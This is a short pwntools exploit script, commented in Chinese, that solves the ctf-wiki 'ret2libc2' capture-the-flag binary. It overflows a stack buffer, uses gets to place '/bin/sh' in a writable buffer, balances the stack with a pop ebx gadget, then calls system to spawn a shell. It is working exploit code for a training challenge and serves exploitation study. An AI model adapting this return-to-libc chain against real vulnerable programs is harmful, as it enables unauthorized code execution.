#!/usr/bin/env python3
# ret2libc2
# 目标二进制：ctf-wiki/ctf-challenges  pwn/stackoverflow/ret2libc/ret2libc2/ret2libc2
#             （与课件地址一致：偏移 0x6c+4 = 112，gets@plt = 0x08048460，
#               system@plt = 0x08048490，buf2 = 0x0804a080）
#
# 有 system@plt，但二进制里没有 "/bin/sh"。
# 先用 gets 把 "/bin/sh" 写进可写的 buf2，再 system(buf2)；
# gets 返回后需要把它的参数从栈上弹掉，用 pop ebx; ret 平衡栈。
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2libc2')

gets_plt   = elf.plt['gets']            # 原题：0x08048460
system_plt = elf.plt['system']          # 原题：0x08048490
buf2       = elf.symbols['buf2']        # 原题：0x0804a080
pop_ebx    = ROP(elf).find_gadget(['pop ebx', 'ret']).address   # 原题：0x0804843d

log.info('gets@plt = %#x, system@plt = %#x, buf2 = %#x, pop ebx;ret = %#x',
         gets_plt, system_plt, buf2, pop_ebx)

offset = 112
payload  = b'A' * offset
payload += p32(gets_plt) + p32(pop_ebx) + p32(buf2)             # gets(buf2)
payload += p32(system_plt) + p32(0xdeadbeef) + p32(buf2)        # system(buf2)

io = process('./ret2libc2')
io.recvuntil(b'What do you think ?')
io.sendline(payload)                # 第一次 gets：溢出并布置 ROP 链
io.sendline(b'/bin/sh')             # 第二次 gets：把 "/bin/sh" 写进 buf2
io.interactive()
